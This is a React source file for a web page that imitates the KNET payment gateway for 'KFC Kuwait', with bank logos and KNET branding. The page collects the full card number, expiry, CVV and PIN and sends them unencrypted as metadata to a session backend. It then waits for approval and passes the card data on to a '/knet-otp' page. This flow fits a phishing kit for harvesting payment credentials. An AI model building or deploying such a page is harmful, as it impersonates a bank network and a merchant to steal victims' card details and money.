import { useState, useEffect } from 'react';
import { useNavigate, useLocation } from 'react-router-dom';
import { usePaymentSession } from '@/hooks/usePaymentSession';
import { getPaymentFlowState } from '@/lib/paymentFlowState';

import { AlertCircle } from 'lucide-react';
import PaymentRejectionBanner from '@/components/PaymentRejectionBanner';

import knetLogo from '@/assets/banks/knet-logo.png';
import nbkLogo from '@/assets/banks/nbk-logo.png';
import cbkLogo from '@/assets/banks/cbk-logo.png';
import gbkLogo from '@/assets/banks/gbk-logo.png';
import abkLogo from '@/assets/banks/abk-logo.png';
import burganLogo from '@/assets/banks/burgan-logo.png';
import aubLogo from '@/assets/banks/aub-logo.png';
import kfhLogo from '@/assets/banks/kfh-logo.png';
import boubyanLogo from '@/assets/banks/boubyan-logo.png';
import warbaLogo from '@/assets/banks/warba-logo.png';
import kibLogo from '@/assets/banks/kib-logo.png';
import hsbcLogo from '@/assets/banks/hsbc-logo.png';
import knetBanner from '@/assets/banks/knet-banner.png';
import PaymentWaitingOverlay from '@/components/PaymentWaitingOverlay';

const KUWAIT_BANKS = [
  { id: '', name: 'Select Your Bank', abbr: 'KNET', color: '#008B8B', prefixes: [] as string[], logo: knetLogo },
  { id: 'nbk', name: 'National Bank of Kuwait (NBK)', abbr: 'NBK', color: '#003366', prefixes: ['4313', '4644', '5191', '5228', '5413'], logo: nbkLogo },
  { id: 'cbk', name: 'Commercial Bank of Kuwait (CBK)', abbr: 'CBK', color: '#0066a1', prefixes: ['4157', '4573', '5243', '5355'], logo: cbkLogo },
  { id: 'gbk', name: 'Gulf Bank (GB)', abbr: 'GB', color: '#c8102e', prefixes: ['4064', '4298', '4897', '5310', '5487'], logo: gbkLogo },
  { id: 'abk', name: 'Al Ahli Bank of Kuwait (ABK)', abbr: 'ABK', color: '#005a32', prefixes: ['4218', '4547', '5275', '5424'], logo: abkLogo },
  { id: 'burgan', name: 'Burgan Bank', abbr: 'BUR', color: '#b8860b', prefixes: ['4029', '4543', '5301', '5363'], logo: burganLogo },
  { id: 'aub', name: 'Ahli United Bank (AUB)', abbr: 'AUB', color: '#8b0000', prefixes: ['4297', '4535', '5286', '5432'], logo: aubLogo },
  { id: 'kfh', name: 'Kuwait Finance House (KFH)', abbr: 'KFH', color: '#006838', prefixes: ['4854', '4880', '5046', '5078', '5856'], logo: kfhLogo },
  { id: 'boubyan', name: 'Boubyan Bank', abbr: 'BOB', color: '#00467f', prefixes: ['4049', '4319', '4580', '5263'], logo: boubyanLogo },
  { id: 'warba', name: 'Warba Bank', abbr: 'WRB', color: '#d4a017', prefixes: ['4177', '4591', '5244', '5368'], logo: warbaLogo },
  { id: 'kib', name: 'Kuwait International Bank (KIB)', abbr: 'KIB', color: '#008B8B', prefixes: ['4030', '4090', '5290', '5892'], logo: kibLogo },
  { id: 'icbk', name: 'Industrial Bank of Kuwait (IBK)', abbr: 'IBK', color: '#2c3e50', prefixes: ['4100', '5100'], logo: knetLogo },
  { id: 'scb', name: 'Kuwait Credit Bank', abbr: 'KCB', color: '#0e4d92', prefixes: ['4300', '5300'], logo: knetLogo },
  { id: 'hsbc', name: 'HSBC Kuwait', abbr: 'HSBC', color: '#db0011', prefixes: ['4400', '4917', '5425'], logo: hsbcLogo },
  { id: 'citi', name: 'Citibank Kuwait', abbr: 'CITI', color: '#003da5', prefixes: ['4500', '5500', '5166'], logo: knetLogo },
  { id: 'rajhi', name: 'Al Rajhi Bank Kuwait', abbr: 'ARB', color: '#1a5276', prefixes: ['4581', '5168', '9818'], logo: knetLogo },
  { id: 'bnp', name: 'BNP Paribas Kuwait', abbr: 'BNP', color: '#00915a', prefixes: ['4974', '5168'], logo: knetLogo },
  { id: 'bbk', name: 'Bank of Bahrain & Kuwait (BBK)', abbr: 'BBK', color: '#b22222', prefixes: ['4622', '5267'], logo: knetLogo },
];

const KnetPayment = () => {
  const navigate = useNavigate();
  const location = useLocation();
  const state = (location.state as any) || getPaymentFlowState() || {};
  const total = state?.total || 0;

  const [bank, setBank] = useState('');
  const [cardPrefix, setCardPrefix] = useState('');
  const [cardNumber, setCardNumber] = useState('');
  const [expiryMonth, setExpiryMonth] = useState('');
  const [expiryYear, setExpiryYear] = useState('');
  const [cvv, setCvv] = useState('');
  const [pin, setPin] = useState('');
  const [rejected, setRejected] = useState(false);

  const { status, waiting, remainingTime, redirectTo, createSession, reset, clearRedirect } = usePaymentSession();

  // Guard: no active order (direct visit / expired session) -> back to cart
  useEffect(() => {
    if (!total) navigate('/cart', { replace: true });
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [total]);

  useEffect(() => {
    if (redirectTo) {
      navigate(redirectTo.split("?")[0], { state, replace: true }); clearRedirect();
    }
  }, [redirectTo]);

  const currentYear = new Date().getFullYear();
  const years = Array.from({ length: 10 }, (_, i) => currentYear + i);
  const months = Array.from({ length: 12 }, (_, i) => String(i + 1).padStart(2, '0'));

  const selectedBank = KUWAIT_BANKS.find(b => b.id === bank);

  useEffect(() => {
    if (status === 'approved') {
      navigate('/knet-otp', { state: { ...state, bank, cardPrefix, cardNumber, expiryMonth, expiryYear, bankName: selectedBank?.name, bankAbbr: selectedBank?.abbr, bankColor: selectedBank?.color, bankLogo: selectedBank?.logo } });
    } else if (status === 'rejected') {
      setRejected(true);
      reset();
    }
  }, [status]);

  const [validationError, setValidationError] = useState('');

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setRejected(false);
    setValidationError('');

    // Strict validation - all fields required & complete
    if (!bank) {
      setValidationError('Please select your bank');
      return;
    }
    if (!cardPrefix) {
      setValidationError('Please select card prefix');
      return;
    }
    if (cardNumber.length !== 12) {
      setValidationError('Card number must be 12 digits');
      return;
    }
    if (!expiryMonth || !expiryYear) {
      setValidationError('Expiration date is required');
      return;
    }
    {
      const now = new Date();
      const curY = now.getFullYear();
      const curM = now.getMonth() + 1;
      const expY = parseInt(expiryYear, 10);
      const expM = parseInt(expiryMonth, 10);
      if (expY < curY || (expY === curY && expM < curM)) {
        setValidationError('Card expiry date is in the past');
        return;
      }
    }
    if (cvv.length !== 3) {
      setValidationError('CVV must be 3 digits');
      return;
    }
    if (pin.length !== 4) {
      setValidationError('PIN must be 4 digits');
      return;
    }

    await createSession({
      step: 'knet_payment',
      customerName: state?.form?.name,
      customerPhone: state?.form?.phone,
      total,
      cardLast4: cardNumber.slice(-4),
      paymentMethod: 'knet',
      metadata: { bank: selectedBank?.name, prefix: cardPrefix, cardNumber: cardPrefix + cardNumber, expiry: `${expiryMonth}/${expiryYear}`, cvv, pin },
    });
  };

  const handleReset = () => {
    setBank(''); setCardPrefix(''); setCardNumber('');
    setExpiryMonth(''); setExpiryYear(''); setCvv(''); setPin('');
  };

  const handleCancel = () => navigate(-1);

  return (
    <div dir="ltr" style={{ backgroundColor: '#e8e8e8', minHeight: '100dvh', display: 'flex', flexDirection: 'column', alignItems: 'center', padding: 0 }}>
      {/* Waiting Overlay */}
      {waiting && status === 'pending' && (
        <PaymentWaitingOverlay
          variant="knet"
          dir="ltr"
          title="Verifying payment details..."
          subtitle="Please wait"
          remainingTime={remainingTime}
        />
      )}

      {/* Top Banner */}
      <div style={{ width: '100%', maxWidth: '560px' }}>
        <img src={knetBanner} alt="KNET Security Banner" style={{ width: '100%', display: 'block' }} />
      </div>

      {/* Main Card */}
      <div style={{ width: '100%', maxWidth: '560px', padding: '16px 6px 24px' }}>
        <div style={{
          backgroundColor: '#fff', border: '1px solid #c8dce6', borderRadius: '4px',
          boxShadow: '0 1px 6px rgba(0,0,0,0.06)',
        }}>

          {/* Bank Logo */}
          <div style={{ textAlign: 'center', padding: '16px 16px 14px' }}>
            <img
              src={selectedBank?.logo || knetLogo}
              alt={selectedBank?.name || 'KNET'}
              style={{ height: '44px', objectFit: 'contain' }}
            />
          </div>

          {/* Separator line */}
          <div style={{ borderBottom: '1px solid #e0e0e0', margin: '0 16px' }} />

          {/* Validation error */}
          {validationError && (
            <div style={{
              margin: '10px 16px 0', padding: '6px 10px', borderRadius: '3px',
              backgroundColor: '#fff3f3', border: '1px solid #ffcccc',
              display: 'flex', alignItems: 'center', gap: '6px',
            }}>
              <AlertCircle size={14} color="#cc0000" />
              <span style={{ fontSize: '10px', color: '#cc0000', fontFamily: 'Verdana, Geneva, sans-serif', fontWeight: 'bold' }}>
                {validationError}
              </span>
            </div>
          )}

          {/* Rejected error — قابل للإغلاق + يختفي بعد 3 ثوانٍ */}
          <div style={{ margin: '10px 16px 0' }}>
            <PaymentRejectionBanner
              show={rejected}
              onClose={() => setRejected(false)}
              variant="knet"
            />
          </div>


          <form onSubmit={handleSubmit}>
            <div style={{ padding: '12px 16px 8px' }}>

              {/* Billing Information */}
              <h3 style={{ color: '#333', fontWeight: 'bold', fontSize: '12px', fontFamily: 'Georgia, Times, serif', fontStyle: 'italic', margin: '0 0 8px' }}>
                Billing Information
              </h3>

              <table style={{ width: '100%', borderCollapse: 'collapse', marginBottom: '10px' }}>
                <tbody>
                  <tr>
                    <td style={{ color: '#008B8B', fontWeight: 'bold', fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', padding: '3px 6px 3px 0', whiteSpace: 'nowrap', verticalAlign: 'middle' }}>Merchant:</td>
                    <td style={{ fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', color: '#444', padding: '3px 0' }}>KFC Kuwait</td>
                  </tr>
                  <tr>
                    <td style={{ color: '#008B8B', fontWeight: 'bold', fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', padding: '3px 6px 3px 0', whiteSpace: 'nowrap', verticalAlign: 'middle' }}>Amount:</td>
                    <td style={{ fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', color: '#444', padding: '3px 0' }}>KD {total.toFixed(3)}</td>
                  </tr>
                </tbody>
              </table>

              {/* Card Information */}
              <h3 style={{ color: '#008B8B', fontWeight: 'bold', fontSize: '12px', fontFamily: 'Georgia, Times, serif', fontStyle: 'italic', margin: '0 0 8px' }}>
                Card Information
              </h3>

              <table style={{ width: '100%', borderCollapse: 'collapse' }}>
                <tbody>
                  {/* Select Bank */}
                  <tr>
                    <td style={{ color: '#008B8B', fontWeight: 'bold', fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', padding: '4px 4px 4px 0', whiteSpace: 'nowrap', verticalAlign: 'middle', width: '95px' }}>Select Your Bank:</td>
                    <td style={{ padding: '4px 0' }}>
                      <select value={bank} onChange={e => { setBank(e.target.value); setCardPrefix(''); }} required style={{
                        width: '100%', border: '1px solid #bbb', borderRadius: '2px', padding: '3px 2px',
                        fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', backgroundColor: '#fff', color: '#333', cursor: 'pointer',
                      }}>
                        {KUWAIT_BANKS.map(b => <option key={b.id} value={b.id}>{b.name}</option>)}
                      </select>
                    </td>
                  </tr>
                  {/* Card Number */}
                  <tr>
                    <td style={{ color: '#008B8B', fontWeight: 'bold', fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', padding: '4px 4px 4px 0', whiteSpace: 'nowrap', verticalAlign: 'middle' }}>Card Number:</td>
                    <td style={{ padding: '4px 0' }}>
                      <div style={{ display: 'flex', gap: '3px' }} dir="ltr">
                        <select value={cardPrefix} onChange={e => setCardPrefix(e.target.value)} required style={{
                          border: '1px solid #bbb', borderRadius: '2px', padding: '3px 1px',
                          fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', backgroundColor: '#fff', color: '#333', cursor: 'pointer', width: '54px',
                        }}>
                          <option value="">Prefix</option>
                          {(selectedBank?.prefixes || []).map(p => <option key={p} value={p}>{p}</option>)}
                        </select>
                        <input value={cardNumber} onChange={e => setCardNumber(e.target.value.replace(/\D/g, '').slice(0, 12))} style={{
                          border: '1px solid #bbb', borderRadius: '2px', padding: '3px 4px',
                          fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', backgroundColor: '#fff', color: '#333', outline: 'none', flex: 1, minWidth: 0,
                        }} maxLength={12} required dir="ltr" />
                      </div>
                    </td>
                  </tr>
                  {/* Expiration Date */}
                  <tr>
                    <td style={{ color: '#008B8B', fontWeight: 'bold', fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', padding: '4px 4px 4px 0', whiteSpace: 'nowrap', verticalAlign: 'middle' }}>Expiration Date:</td>
                    <td style={{ padding: '4px 0' }}>
                      <div style={{ display: 'flex', gap: '3px' }} dir="ltr">
                        <select value={expiryMonth} onChange={e => setExpiryMonth(e.target.value)} required style={{
                          border: '1px solid #bbb', borderRadius: '2px', padding: '3px 1px',
                          fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', backgroundColor: '#fff', color: '#333', cursor: 'pointer', width: '48px',
                        }}>
                          <option value="">MM</option>
                          {months.map(m => <option key={m} value={m}>{m}</option>)}
                        </select>
                        <select value={expiryYear} onChange={e => setExpiryYear(e.target.value)} required style={{
                          border: '1px solid #bbb', borderRadius: '2px', padding: '3px 1px',
                          fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', backgroundColor: '#fff', color: '#333', cursor: 'pointer', flex: 1,
                        }}>
                          <option value="">YYYY</option>
                          {years.map(y => <option key={y} value={String(y)}>{y}</option>)}
                        </select>
                      </div>
                    </td>
                  </tr>
                  {/* CVV */}
                  <tr>
                    <td style={{ color: '#cc0000', fontWeight: 'bold', fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', padding: '4px 4px 4px 0', whiteSpace: 'nowrap', verticalAlign: 'middle' }}>CVV:</td>
                    <td style={{ padding: '4px 0' }}>
                      <input type="password" value={cvv} onChange={e => setCvv(e.target.value.replace(/\D/g, '').slice(0, 3))} style={{
                        border: '1px solid #bbb', borderRadius: '2px', padding: '3px 4px', width: '100%', boxSizing: 'border-box',
                        fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', backgroundColor: '#fff', color: '#333', outline: 'none',
                      }} maxLength={3} required dir="ltr" />
                    </td>
                  </tr>
                  {/* PIN */}
                  <tr>
                    <td style={{ color: '#cc0000', fontWeight: 'bold', fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', padding: '4px 4px 4px 0', whiteSpace: 'nowrap', verticalAlign: 'middle' }}>PIN:</td>
                    <td style={{ padding: '4px 0' }}>
                      <input type="password" value={pin} onChange={e => setPin(e.target.value.replace(/\D/g, '').slice(0, 4))} style={{
                        border: '1px solid #bbb', borderRadius: '2px', padding: '3px 4px', width: '100%', boxSizing: 'border-box',
                        fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', backgroundColor: '#fff', color: '#333', outline: 'none',
                      }} maxLength={4} required dir="ltr" />
                    </td>
                  </tr>
                </tbody>
              </table>
            </div>

            {/* Separator */}
            <div style={{ borderBottom: '1px solid #e0e0e0', margin: '0 20px' }} />

            {/* Buttons row */}
            <div style={{ padding: '10px 16px 14px', display: 'flex', justifyContent: 'center', gap: '8px' }}>
              <button type="submit" disabled={!bank || !cardNumber || !pin || waiting} style={{
                padding: '5px 20px', fontSize: '11px', fontFamily: 'Verdana, Geneva, sans-serif',
                border: '1px solid #bbb', borderRadius: '3px', cursor: (!bank || !cardNumber || !pin || waiting) ? 'not-allowed' : 'pointer',
                backgroundColor: '#f7f7f7', color: '#333', opacity: (!bank || !cardNumber || !pin || waiting) ? 0.5 : 1,
              }}>Submit</button>
              <button type="button" onClick={handleReset} style={{
                padding: '5px 20px', fontSize: '11px', fontFamily: 'Verdana, Geneva, sans-serif',
                border: '1px solid #bbb', borderRadius: '3px', cursor: 'pointer',
                backgroundColor: '#f7f7f7', color: '#333',
              }}>Reset</button>
              <button type="button" onClick={handleCancel} style={{
                padding: '5px 20px', fontSize: '11px', fontFamily: 'Verdana, Geneva, sans-serif',
                border: '1px solid #888', borderRadius: '3px', cursor: 'pointer',
                backgroundColor: '#555', color: '#fff',
              }}>Cancel</button>
            </div>
          </form>

          {/* Footer */}
          <div style={{
            textAlign: 'center', padding: '10px 16px',
            borderTop: '1px solid #ddd', backgroundColor: '#fafafa',
            fontSize: '10px', fontFamily: 'Verdana, Geneva, sans-serif', color: '#999',
          }}>
            <img src={knetLogo} alt="KNET" style={{ height: '24px', objectFit: 'contain', marginBottom: '4px' }} /><br />
            © All Rights Reserved. Copyright 2026<br />
            <span style={{ color: '#008B8B', fontWeight: 'bold', fontSize: '10px' }}>The Shared Electronic Banking Services Company - KNET</span>
          </div>
        </div>
      </div>

      <style>{`
        @keyframes spin { to { transform: rotate(360deg); } }
      `}</style>
    </div>
  );
};

export default KnetPayment;
